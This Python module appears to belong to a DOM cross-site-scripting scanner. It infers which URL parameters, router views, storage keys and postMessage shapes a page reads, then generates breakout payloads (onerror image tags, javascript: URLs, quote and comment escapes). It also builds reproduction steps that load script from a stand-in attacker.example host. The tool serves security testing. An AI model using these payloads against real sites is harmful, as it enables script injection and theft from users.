"""What to put into a page's address, its window name or a message, and how to get from
where it arrives to running script. Pure functions; nothing is sent.

Every probe carries one random word, `mark`. While looking, each input holds the mark with
a number; while proving, the word is the name of a function only the test browser has.
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass
from typing import Any, Iterable, Mapping, Sequence
from urllib.parse import parse_qsl, quote, urljoin, urlsplit, urlunsplit

MAX_NAMES = 25  # parameters guessed from the scripts
MAX_VIEW_NAMES = 50  # the same for the views of a router, which cost no requests
MAX_MESSAGES = 24
MAX_ROUTES = 60
_LEFT_AS_IS = ":/()!*,;@$~-._"  # code that does not decode still gets them

_NAMES = (
    re.compile(r"""(?i)\b(?:get|has|getAll|\w*param\w*|\w*query\w*)\(\s*["'`]([\w.\-\[\]]{1,40})["'`]"""),
    re.compile(r"[?&#]([A-Za-z_][\w\-]{0,39})="),
    re.compile(r"(?i)\b(?:params|query|qs|args|search|hash)\.([A-Za-z_]\w{0,39})\b"),
)
# What only a router hands out: names of the address, wherever they are read.
_ROUTER_NAMES = (
    re.compile(r"""\b(?:queryParams|queryParamMap|paramMap|searchParams)\??\.(?:(?:get|has|getAll)\(\s*["'`])?([A-Za-z_][\w\-]{0,39})"""),
    re.compile(r"\bqueryParams\s*:\s*\{\s*([A-Za-z_]\w{0,39})\s*:"),
    re.compile(r"\$route\.query\.([A-Za-z_]\w{0,39})"),
)
# How the views of a router read them. Their scripts do not mention the address itself.
_VIEW_NAMES = (
    re.compile(r"""\.(?:get|getAll|has)\(\s*["'`]([A-Za-z_][\w.\-\[\]]{0,39})["'`]\s*\)"""),
    re.compile(r"\bquery\??\.([A-Za-z_]\w{0,39})\b(?!\s*\()"),
)
_VIEW_TAKES = re.compile(r"\{([\w\s,:$='\"!.]{1,200})\}\s*=\s*[\w$.()]{0,60}\bquery\b")
_ROUTE = re.compile(r"""\bpath\s*:\s*(["'`])(/|/?[\w\-.~:]+(?:\([^"'`/\s]{1,40}\))?[?*+]?(?:/(?:[\w\-.~:]+(?:\([^"'`/\s]{1,40}\))?[?*+]?|\*))*)\1""")
_DIGITS_ONLY = re.compile(r":\w+\((?:\\{1,2}d|\[0-9\])[+*]?\)")
_TOLD_APART = re.compile(r"""\([^"'`/\s]{1,40}\)|[?*+]""")
_BRACKETS = re.compile(r""""(?:\\.|[^"\\\n])*"|'(?:\\.|[^'\\\n])*'|`(?:\\.|[^`\\])*`|[()\[\]{}]""")
_ROUTE_OF = re.compile(r"\b(?:component|components|children|element|loadChildren|loadComponent|redirectTo|redirect|canActivate|lazy)\b")
_HASH_ROUTE = re.compile(r"""#(!?)/([^"'`\s#<>\\{}$]{0,120})""")
_LEAVES = re.compile(r"(?i)log-?out|sign-?out|log-?off")
_READS_ADDRESS = re.compile(r"\blocation\b|URLSearchParams|document\.URL")
_NOT_NAMES = frozenset((
    "get", "has", "set", "append", "delete", "split", "replace", "slice", "substr", "substring", "indexOf", "length", "toString", "match", "forEach",
    "keys", "entries", "push", "join", "map", "pipe", "subscribe", "test", "search", "startsWith", "includes", "charAt", "trim", "getAll", "content-type", "Content-Type"))
_LISTENS = re.compile(r"""["'`]message["'`]\s*,\s*(?:\w+\.)*(\w+)?|\bonmessage\s*=\s*(\w+)?""")
_PROPERTY = re.compile(r"(?<=[\w$)\]?])\.([A-Za-z_]\w{0,39})\b(?!\s*\()")
_CHAIN = re.compile(r"\bdata\??\.([A-Za-z_]\w{0,39})\??\.([A-Za-z_]\w{0,39})\b(?!\s*\()")
_TAKEN_APART = re.compile(r"\{([\w\s,:]{1,300})\}\s*=\s*")
_EQUALS = re.compile(r"""\.([A-Za-z_]\w{0,39})\s*[!=]==?\s*["'`]([^"'`\\]{1,60})["'`]|["'`]([^"'`\\]{1,60})["'`]\s*[!=]==?\s*(?:\w+\.)*?\w+\.([A-Za-z_]\w{0,39})\b""")
_SWITCH = re.compile(r"\bswitch\s*\([^(){}]*?\.?([A-Za-z_]\w{0,39})\s*\)")
_CASE = re.compile(r"""\bcase\s*["'`]([^"'`\\]{1,60})["'`]""")
_NOT_DATA = _NOT_NAMES | frozenset((
    "data", "origin", "source", "ports", "innerHTML", "outerHTML", "textContent", "innerText", "body", "href", "style", "location", "document", "window",
    "parentNode", "firstChild", "className", "prototype", "currentTarget", "preventDefault", "log", "parse", "stringify"))


@dataclass(frozen=True, eq=False)
class Input:
    """One thing an attacker sets. shape: the message, where None stands for the value;
    as_text: it is sent as JSON text; base: what the captured address had there; route: the
    view of the page it is for, as "#/order/:id", or "/order/:id" for views with an address."""

    source: str  # "query", "hash", "window.name", "referrer" or "message"
    name: str = ""
    base: str = ""
    shape: Any = None
    as_text: bool = False
    route: str = ""

    @property
    def told(self) -> str:
        if self.route.startswith("/"):
            return f"{self.name[1:]} in the path ({self.route})" if self.name.startswith(":") else f"the parameter {self.name} of the view {self.route}"
        if self.route:
            return f"{self.name.lstrip(':')} in the fragment ({self.route}{'' if self.name.startswith(':') else f'?{self.name}='})"
        return {"query": f"the parameter {self.name}", "hash": f"{self.name} in the fragment" if self.name else "the fragment (#)",
                "message": "a postMessage" + (f" ({self.name})" if self.name else "")}.get(self.source, self.source)


def parameter_names(scripts: Sequence[str]) -> list[str]:
    """Names that the scripts of a page read from its address, likely ones first."""
    sure = dict.fromkeys(m.group(1) for text in scripts for p in _ROUTER_NAMES for m in p.finditer(text[:5_000_000]) if m.group(1) not in _NOT_NAMES)
    near: dict[str, None] = {}
    far: dict[str, None] = {}
    for text in sorted(scripts, key=len)[:40]:
        places = [m.start() for m in _READS_ADDRESS.finditer(text[:2_000_000])][:200]
        if not places:
            continue
        for pattern in _NAMES:
            for match in pattern.finditer(text[:2_000_000]):
                name = match.group(1)
                if name in _NOT_NAMES:
                    continue
                (near if any(-200 < match.start() - at < 1500 for at in places) else far).setdefault(name)
    return list(dict.fromkeys([*sure, *near, *far]))[:MAX_NAMES]


def view_names(scripts: Sequence[str], names: Sequence[str]) -> list[str]:
    """names, and what the views of a router read by name, from any script of the page."""
    out = dict.fromkeys(names)
    for text in sorted(scripts, key=len)[:200]:
        for pattern in _VIEW_NAMES:
            out.update(dict.fromkeys(m.group(1) for m in pattern.finditer(text[:2_000_000]) if m.group(1) not in _NOT_NAMES))
        for taken in _VIEW_TAKES.findall(text[:2_000_000]):
            out.update(dict.fromkeys(n for n in re.findall(r"(?:^|,)\s*([A-Za-z_]\w{0,39})", taken) if n not in _NOT_NAMES))
        if len(out) >= MAX_VIEW_NAMES:
            break
    return list(out)[:MAX_VIEW_NAMES]


def _around(text: str, start: int, end: int) -> tuple[str, str, int]:
    """(what stands before the object that text[start:end] is in, the object without what is
    nested in it, where the object ends)."""
    at, depth, own = start, 0, []
    while at > max(0, start - 3000):
        at -= 1
        char = text[at]
        if char in ")]}":
            depth += 1
        elif char in "([{":
            if not depth:
                break
            depth -= 1
        elif not depth:
            own.append(char)
    own = own[::-1]
    before, depth, last = text[max(0, at - 60):at], 0, end
    for m in _BRACKETS.finditer(text, end, min(len(text), end + 50_000)):
        if not depth:
            own.append(text[last:m.start()])
        if m.group() in ("(", "[", "{"):
            depth += 1
        elif m.group() in (")", "]", "}"):
            if not depth:
                return before, "".join(own), m.end()
            depth -= 1
        last = m.end()
    return before, "".join(own) + (text[last:end + 160] if not depth else ""), end


def _declared(text: str) -> tuple[list[str], list[tuple[str, bool]], list[str]]:
    """Paths that a router is told, those inside another one joined to it: children in the
    object of a route, or further arguments of the call that makes it, as JSX becomes.
    Then those of them that say more is declared elsewhere (and whether that is in another
    file for certain), and those that may be that."""
    found: list[str] = []
    open_ended: list[tuple[str, bool]] = []
    loose: list[str] = []
    within: list[tuple[int, str]] = []
    for m in _ROUTE.finditer(text):
        before, own, end = _around(text, m.start(), m.end())
        if not _ROUTE_OF.search(own):
            continue
        within = [(until, path) for until, path in within if m.start() < until]
        path = _TOLD_APART.sub("", _DIGITS_ONLY.sub("1", m.group(2))).rstrip("/")
        if within and not path.startswith("/"):
            path = f"{within[-1][1]}/{path}"
        elif not path.startswith("/"):
            loose.append(path)
        found.append(path)
        if re.search(r"[\w$)]\s*,\s*$", before):
            end = _around(text, end, end)[2]
        within.append((end, path))
        if m.group(2).endswith("/*") or "loadChildren" in own:
            open_ended.append((path, "loadChildren" in own))
    return found, open_ended, loose


def routes(scripts: Sequence[str], links: Sequence[str], base: str = "/") -> dict[str, list[str]]:
    """The views of a page, with the parameter names their links carry: "#/view" when a link
    or the address of the page has that form, otherwise addresses below base."""
    out: dict[str, list[str]] = {}
    mark = next((f"#{m.group(1)}/" for link in links if (m := _HASH_ROUTE.search(link))), "")
    in_fragment = bool(mark)
    mark = mark or base

    def add(path: str, query: str = "") -> None:
        path = path.strip("/")
        if path and not _LEAVES.search(path) and (mark + path in out or len(out) < MAX_ROUTES):
            names = out.setdefault(mark + path, [])
            names += [n for n, _ in parse_qsl(query, keep_blank_values=True) if n not in names]

    for text in [*links, *scripts] if in_fragment else ():
        for match in _HASH_ROUTE.finditer(text[:5_000_000]):
            path, _, query = match.group(2).partition("?")
            add(path, query)
    told = [_declared(text[:5_000_000]) for text in scripts]
    declared = [path for found, _, _ in told for path in found]
    elsewhere = [f"{start}/{path}" for _, starts, own in told for start, in_a_file in starts
                 for _, _, loose in told if not (in_a_file and loose is own) for path in loose if path != start]
    for path in sorted(dict.fromkeys(declared), key=lambda p: ":" not in p):  # those with a value in them first
        add(path)
    for path in elsewhere:  # guesses, so after what is certain
        add(path)
    for link in links if not in_fragment else ():
        path, _, query = link.partition("#")[0].partition("?")
        if path in out:
            add(path[len(base):], query)
    return out


_STORED = re.compile(r"""\b(localStorage|sessionStorage)\.(?:getItem\(\s*(?:(["'`])([^"'`]{1,80})\2|([A-Za-z_$][\w$]*))\s*\)|([A-Za-z_]\w{0,60})\b(?!\s*\())""")
_TOKEN_KEY = re.compile(r"(?i)token|jwt|bearer|auth|session|credential")
_OBJECT_KEY = re.compile(r"(?i)user|auth|session|account|login|token|credential")
_OTHER_KEY = re.compile(r"(?i)csrf|xsrf|refresh|tmp|temp|expir|guest|redirect|device|push")


def _leaves(value: Any, out: dict[str, str]) -> dict[str, str]:
    if isinstance(value, Mapping):
        for key, inner in value.items():
            if isinstance(inner, (Mapping, list)):
                _leaves(inner, out)
            elif inner is not None:
                out.setdefault(str(key).lower(), inner if isinstance(inner, str) else json.dumps(inner))
    elif isinstance(value, list):
        for inner in value[:3]:
            _leaves(inner, out)
    return out


def login_storage(scripts: Sequence[str], token: str, answer: Any) -> dict[str, dict[str, str]]:
    """What a page would keep of its login in localStorage and sessionStorage, for the keys
    its scripts read. answer: the JSON that the server gave the token in, or None."""
    out: dict[str, dict[str, str]] = {"localStorage": {}, "sessionStorage": {}}
    leaves = _leaves(answer, {})
    for text in scripts:
        for m in _STORED.finditer(text[:5_000_000]):
            key = m.group(3) or m.group(5) or ""
            if m.group(4):
                told = re.search(rf"""(?<![\w$.]){re.escape(m.group(4))}\s*=\s*["'`]([^"'`]{{1,80}})["'`]""", text)
                key = told.group(1) if told else ""
            if not key or key in ("length", "getItem") or _OTHER_KEY.search(key) or key in out[m.group(1)]:
                continue
            if re.search(r"JSON\.parse\(\s*(?:window\.)?$", text[max(0, m.start() - 24):m.start()]):
                if _OBJECT_KEY.search(key):
                    out[m.group(1)][key] = json.dumps(answer if isinstance(answer, Mapping) else dict.fromkeys(("token", "accessToken", "access_token"), token))
            elif key.lower() in leaves:
                out[m.group(1)][key] = leaves[key.lower()]
            elif _TOKEN_KEY.search(key):
                out[m.group(1)][key] = token
    return out


def route_inputs(found: Mapping[str, Sequence[str]], names: Sequence[str]) -> list[list[Input]]:
    """What an attacker sets in each view: the parts of its path that vary, and its parameters."""
    def item(route: str, name: str) -> Input:
        return Input("query" if route.startswith("/") else "hash", name, route=route)

    return [[*(item(route, part) for part in route.split("/") if part.startswith(":") and len(part) > 1),
             *(item(route, name) for name in list(dict.fromkeys([*own, *names]))[:MAX_VIEW_NAMES])] for route, own in found.items()]


def message_inputs(scripts: Sequence[str]) -> list[Input]:
    """Messages in the shapes that the handlers seem to expect, one Input for each place in them."""
    shapes: dict[str, Any] = {}
    listens = False
    for text in scripts:
        for match in list(_LISTENS.finditer(text))[:10]:
            listens = True
            code = text[match.start():match.start() + 2500]
            name = match.group(1) or match.group(2)
            if name and name != "function" and (there := re.search(rf"\bfunction\s+{name}\b|\b{name}\s*[=:]\s*(?:async\s*)?(?:function|\()", text)):
                code = text[there.start():there.start() + 2500]
            names = dict.fromkeys(n for n in _PROPERTY.findall(code) if n not in _NOT_DATA)
            for taken in _TAKEN_APART.findall(code):
                names.update(dict.fromkeys(n for n in re.findall(r"(?:^|,)\s*(\w+)", taken) if n not in _NOT_DATA))
            chains: dict[str, dict[str, None]] = {}
            for outer, inner in _CHAIN.findall(code):
                if inner not in _NOT_NAMES:
                    chains.setdefault(outer, {})[inner] = None
            asked: dict[str, list[str]] = {}
            for a, b, c, d in _EQUALS.findall(code):
                asked.setdefault(a or d, []).append(b or c)
            for switch in _SWITCH.finditer(code):
                asked.setdefault(switch.group(1), []).extend(_CASE.findall(code[switch.end():]))
            whole = {**dict.fromkeys(list(names)[:12]), **{k: dict.fromkeys(v) for k, v in chains.items()}}
            whole = {k: v for k, v in whole.items() if k != "type" or asked.get("type")}
            for key, values in asked.items():
                if key in ("origin", "data", "source"):
                    continue
                for value in dict.fromkeys(values[:10]):
                    others = {k: v[0] for k, v in asked.items() if k not in (key, "origin", "data", "source") and v}
                    shape = {**whole, **others, key: value}
                    shapes.setdefault(json.dumps(shape), shape)
            if whole and not shapes:
                shapes.setdefault(json.dumps(whole), whole)
    if not listens:
        return []
    out = [Input("message", "the message itself")]
    messages = 1
    for shape in shapes.values():
        for as_text in (False, True):
            if messages < MAX_MESSAGES:
                messages += 1
                out += [Input("message", path, shape=shape, as_text=as_text) for path in _places(shape)]
    return out


def _places(shape: Mapping[str, Any], before: str = "") -> list[str]:
    out = []
    for key, value in shape.items():
        if value is None:
            out.append(before + key)
        elif isinstance(value, Mapping):
            out += _places(value, f"{before}{key}.")
    return out


def message(shape: Any, as_text: bool, values: Mapping[str, str]) -> Any:
    """The message with a value at each of its places; places without one get "x"."""
    if shape is None:
        return next(iter(values.values()), "x")

    def fill(part: Mapping[str, Any], before: str) -> dict[str, Any]:
        return {k: values.get(before + k, "x") if v is None else fill(v, f"{before}{k}.") if isinstance(v, Mapping) else v for k, v in part.items()}

    filled = fill(shape, "")
    return json.dumps(filled) if as_text else filled


def address(url: str, values: Mapping[Input, str]) -> str:
    """The address with values for its parameters and fragment; the rest stays."""
    parts = urlsplit(url)
    wanted = {i.name: v for i, v in values.items() if i.source == "query" and not i.route}
    pairs = []
    for name, value in parse_qsl(parts.query, keep_blank_values=True):
        pairs.append(f"{quote(name, safe='')}={quote(wanted.pop(name, value), safe=_LEFT_AS_IS)}")
    pairs += [f"{quote(name, safe='')}={quote(value, safe=_LEFT_AS_IS)}" for name, value in wanted.items()]
    query = "&".join(pairs) if any(i.source == "query" for i in values) else parts.query
    if route := next((i.route for i in values if i.route), ""):
        given = {i.name: v for i, v in values.items() if i.route}
        path = "/".join(quote(given.pop(part, "1"), safe="!*,@$~-._") if part.startswith(":") and len(part) > 1 else part for part in route.split("/"))
        start = f"{parts.scheme}://{parts.netloc}" if route.startswith("/") else urlunsplit(parts._replace(fragment=""))
        return start + path + ("?" if given else "") + "&".join(
            f"{quote(name, safe='')}={quote(value, safe=_LEFT_AS_IS)}" for name, value in given.items())
    fragment = "&".join([*(v.replace("%", "%25") for i, v in values.items() if i.source == "hash" and not i.name),
                         *(f"{quote(i.name, safe='')}={quote(v, safe=_LEFT_AS_IS)}" for i, v in values.items() if i.source == "hash" and i.name)])
    return urlunsplit(parts._replace(query=query, fragment=fragment))


# --- from where it arrives to running script ----------------------------------------------------

_RAW_TEXT = re.compile(r"(?i)<(/?)(script|style|textarea|title|noscript|xmp|iframe|noembed|noframes)\b[^>]*>")


def markup_place(before: str) -> str:
    """What ends the place in markup that this text leaves off at."""
    opened = ""
    for match in _RAW_TEXT.finditer(before):
        name = match.group(2).lower()
        if not opened and not match.group(1):
            opened = name
        elif match.group(1) and name == opened:
            opened = ""
    if opened:
        return f"</{opened}>"
    if before.rfind("<!--") > before.rfind("-->"):
        return "-->"
    at, inside, quoted = 0, False, ""
    while at < len(before):
        char = before[at]
        if quoted:
            if char == quoted:
                quoted = ""
        elif inside:
            if char in "\"'" and before[:at].rstrip().endswith("="):
                quoted = char
            elif char == ">":
                inside = False
        elif char == "<" and re.match(r"</?[A-Za-z]", before[at:at + 3]):
            inside = True
        at += 1
    return f"{quoted}>" if inside else ""


def _address_attribute(before: str) -> bool:
    return re.search(r"""(?i)\s(?:href|src|action|formaction|data)\s*=\s*["']?$""", before[-60:]) is not None


def code_place(before: str) -> str:
    """The quote or comment this code leaves off in: a quote, "`", "//", "/*" or nothing."""
    at, inside = 0, ""
    while at < len(before):
        two = before[at:at + 2]
        if inside in ("'", '"', "`"):
            if before[at] == "\\":
                at += 2
                continue
            if before[at] == inside:
                inside = ""
        elif inside == "//":
            if before[at] == "\n":
                inside = ""
        elif inside == "/*":
            if two == "*/":
                inside = ""
                at += 1
        elif two in ("//", "/*"):
            inside = two
            at += 1
        elif before[at] in "'\"`":
            inside = before[at]
        at += 1
    return inside


def proofs(kind: str, before: str, mark: str) -> list[str]:
    """Values to try, best first. kind: markup, code, script (the address of one) or address."""
    run = f"{mark}(origin)"
    if kind == "markup":
        image = f"<img/src/onerror={run}>"
        out = [markup_place(before) + image]
        if _address_attribute(before):
            out.append(f"javascript:{run}")
        return list(dict.fromkeys([*out, f"\"'></title></textarea></style></script></noscript>-->{image}"]))
    if kind == "code":
        place = code_place(before)
        if place == "`":
            return ["${" + run + "}", f"`-{run}-`"]
        if place in ("'", '"'):
            return [f"{place}-{run}-{place}", f"{place};{run}//", f"{place});{run}//", f"\\{place}-{run}//"]
        if place:
            return [f"\n{run}//" if place == "//" else f"*/{run}//"]
        return [run, f"0;{run}//", f"0);{run}//"]
    if kind == "script":
        return [f"//{mark}.invalid/x.js", f"https://{mark}.invalid/x.js", f"data:text/javascript,{run}//"]
    return [f"javascript:{run}", f"https://{mark}.invalid/", f"//{mark}.invalid/"]


def starts_there(value: str, before: str, base: str, page: str) -> bool:
    """Whether what the attacker gives is the start of an address."""
    if base and before.endswith(base):
        before = before[:-len(base)]
    return before in ("", urljoin(page, ".")) or (bool(before) and before == urljoin(page, "/") and value.startswith("/"))


def shown_proof(item: Input, page: str, value: str, mark: str) -> str:
    """How a person repeats it, with alert() for the function only the test browser has."""
    value = value.replace(f"{mark}(origin)", "alert(origin)").replace(f"{mark}.invalid", "attacker.example")
    if item.source in ("query", "hash"):
        return address(page, {item: value})
    target = json.dumps(page)
    if item.source == "window.name":
        script = f"open({target}, {json.dumps(value)})"
    elif item.source == "referrer":
        return f"A link to {page} with referrerpolicy=unsafe-url, on a page whose address ends with ?{value}"
    else:
        sent = message(item.shape, item.as_text, {item.name: value})
        script = f"w = open({target}); setTimeout(() => w.postMessage({json.dumps(sent, ensure_ascii=False)}, '*'), 3000)"
    return "On a page of the attacker, after a click: " + script
